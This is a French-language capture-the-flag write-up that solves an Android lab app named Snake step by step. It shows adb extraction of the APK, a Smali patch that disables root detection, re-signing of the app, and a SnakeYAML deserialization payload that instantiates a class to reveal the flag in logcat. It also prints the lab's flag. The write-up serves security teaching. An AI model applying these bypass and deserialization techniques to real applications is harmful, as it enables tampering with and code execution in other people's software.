# LAB-19-Snake-R-solution-d-taill-e-tape-par-tape
# 🐍 LAB 19 — Snake

# 🎯 Objectif du laboratoire

Ce laboratoire a pour objectif d’exploiter une vulnérabilité de désérialisation utilisant **SnakeYAML** dans une application Android afin :

* d’instancier dynamiquement la classe `BigBoss` ;
* de contourner certaines protections de sécurité ;
* de déclencher l’affichage du flag dans `logcat`.

L’analyse combine :

* reverse engineering Android ;
* patch Smali ;
* instrumentation système Android ;
* exploitation de désérialisation YAML.

---

# 🛠️ Outils utilisés

| Outil           | Utilisation                            |
| --------------- | -------------------------------------- |
| apktool         | Décompilation / recompilation APK      |
| JADX            | Analyse statique Java                  |
| uber-apk-signer | Signature APK                          |
| adb             | Communication avec l’émulateur Android |

---

# 📱 Étape 1 — Extraction de l’APK

L’application installée sur l’émulateur Android est d’abord localisée puis extraite.

Commande utilisée :

```bash id="w7m4qe"
adb shell pm path com.pwnsec.snake
```

Cette commande permet d’obtenir l’emplacement du fichier APK sur l’appareil Android.

Extraction de l’APK :

```bash id="r3x9ku"
adb pull /data/app/.../base.apk snake_real.apk
```

Le fichier APK est ensuite récupéré localement pour l’analyse statique et les modifications Smali.

---

# 🔍 Étape 2 — Analyse statique avec JADX

L’APK est ouvert dans **JADX** afin d’analyser les classes Java principales.

---

# Analyse de la classe `BigBoss`

La classe :

```text id="n6u2pk"
BigBoss
```

contient une logique de validation basée sur une chaîne spécifique.

Le constructeur :

* reçoit une `String` en paramètre ;
* compare la valeur avec :

```text id="k8v5rd"
Snaaaaaaaaaaaaaake
```

(16 caractères `a`).

Si la condition est valide :

* la méthode :

```text id="f1m7xt"
hexToAscii()
```

est appelée ;

* le flag est affiché dans `logcat` avec le tag :

```text id="c4q9we"
BigBoss
```

---

# Analyse de `MainActivity`

La classe :

```text id="z2r8hy"
MainActivity
```

contient plusieurs mécanismes importants.

---

## Détection Root

La méthode :

```text id="y5t1na"
isDeviceRooted()
```

effectue plusieurs vérifications :

* présence de binaires root ;
* applications de gestion root ;
* partition système modifiable ;
* shell root accessible.

---

## Chargement du YAML

La méthode :

```text id="x7m3kc"
C()
```

effectue les opérations suivantes :

* lit l’extra Intent :

```text id="u9p6vd"
SNAKE
```

* vérifie si sa valeur est :

```text id="b3q1rt"
BigBoss
```

* charge ensuite le fichier :

```text id="e8w5jn"
/sdcard/Snake/Skull_Face.yml
```
<img width="1405" height="971" alt="image" src="https://github.com/user-attachments/assets/b70f8543-ded4-472e-af7e-055addbc6c08" />


* parse le contenu avec **SnakeYAML**.

Cette logique ouvre la voie à une désérialisation contrôlée.

---

<img width="1483" height="868" alt="image" src="https://github.com/user-attachments/assets/29002302-962f-41f7-a936-170749a2f241" />

# 🔧 Étape 3 — Décompilation et patch Smali

## Décompilation de l’APK

<img width="1270" height="555" alt="image" src="https://github.com/user-attachments/assets/0ac84f35-5db2-4e9c-9499-9feb8c1d7c72" />

Commande utilisée :

```bash id="m2x8fw"
java -jar apktool_3.0.2.jar d snake_real.apk -o snake_smali
```

Cette étape génère les fichiers Smali modifiables.

---

# Patch de `isDeviceRooted()`

Le mécanisme de détection root est neutralisé via modification Smali.

---

## Code original

```java id="z4q7vc"
public static boolean isDeviceRooted(Context context) {
    return checkForDangerousBinaries() || checkForRootManagementApps(context) 
        || checkForWritableSystem() || checkForRootShell();
}
```

---

## Code patché

```smali id="k1m9pr"
.method public static isDeviceRooted(Landroid/content/Context;)Z
    .locals 1

    const/4 p0, 0x0

    return p0
.end method
```

Le patch force systématiquement le retour :

```text id="d6u4xt"
false
```

ce qui désactive entièrement la protection anti-root.

---

# ✍️ Étape 4 — Signature de l’APK

<img width="1458" height="667" alt="image" src="https://github.com/user-attachments/assets/6eabdce4-16f9-4f19-ac04-772f570edd85" />

Après modification, l’APK doit être recompilé et signé.

Commande utilisée :

```bash id="q5v8na"
java -jar uber-apk-signer.jar --apks snake_patched.apk
```

Cette étape génère un APK signé avec un debug keystore.

---

# 📲 Étape 5 — Installation de l’APK patché

<img width="1553" height="265" alt="image" src="https://github.com/user-attachments/assets/f121cdbc-76c1-47f5-a433-7e11db394d09" />

L’ancienne version est supprimée :

```bash id="w1x7mt"
adb uninstall com.pwnsec.snake
```

Puis installation de l’APK patché :

```bash id="p8r3ke"
adb install snake_patched-aligned-debugSigned.apk
```

L’application modifiée est désormais prête à être exploitée.

---

# 💣 Étape 6 — Création du payload SnakeYAML

<img width="1325" height="49" alt="image" src="https://github.com/user-attachments/assets/2d76572c-9a1b-4914-896e-565b23fabc98" />

Le dossier cible est créé :

```bash id="n4u2wc"
adb shell mkdir -p /sdcard/Snake
```

Puis le payload YAML est transféré :

```bash id="y7q5dk"
adb push Skull_Face.yml /sdcard/Snake/Skull_Face.yml
```

---

# Contenu du payload YAML

```yaml id="x9m6pv"
!!com.pwnsec.snake.BigBoss ["Snaaaaaaaaaaaaaake"]
```

Ce payload force SnakeYAML à instancier directement la classe :

```text id="a2w8te"
BigBoss
```

avec le paramètre attendu.

---

# 🚀 Étape 7 — Lancement via Intent Android

L’application est démarrée avec un extra Intent spécifique :

```bash id="v6k1zn"
adb shell am start -n com.pwnsec.snake/.MainActivity -e SNAKE BigBoss
```

Cette commande :

* ouvre `MainActivity` ;
* définit :

```text id="j8p3rd"
SNAKE=BigBoss
```

* déclenche le parsing du fichier YAML.

---

# 🏁 Étape 8 — Récupération du FLAG

Le flag est ensuite récupéré dans les logs Android :

```bash id="r5x2mq"
adb logcat -s BigBoss:I
```

---

# 🚩 Flag obtenu

```text id="u1v9kc"
PWNSEC{W3'r3_N0t_T00l5_0f_The_g0v3rnm3n7_0R_4ny0n3_3ls3}
```

---

# 📌 Résumé du laboratoire

| Étape | Action                             |
| ----- | ---------------------------------- |
| 1     | Extraction de l’APK                |
| 2     | Analyse statique avec JADX         |
| 3     | Patch Smali de `isDeviceRooted()`  |
| 4     | Signature APK                      |
| 5     | Installation de l’APK modifié      |
| 6     | Création du payload SnakeYAML      |
| 7     | Déclenchement via Intent Android   |
| 8     | Récupération du flag avec `logcat` |

---

# ✅ Conclusion

Ce laboratoire démontre plusieurs concepts avancés de sécurité Android :

* analyse statique Java ;
* patch Smali ;
* désactivation de protections root ;
* exploitation de désérialisation SnakeYAML ;
* utilisation d’Intent Android ;
* récupération d’informations via `logcat`.

L’étude met également en évidence les risques liés :

* au parsing non sécurisé de données YAML ;
* à la désérialisation arbitraire ;
* à l’exposition de composants Android ;
* aux protections root insuffisantes.

Toutes les manipulations présentées restent limitées à un environnement pédagogique et autorisé.
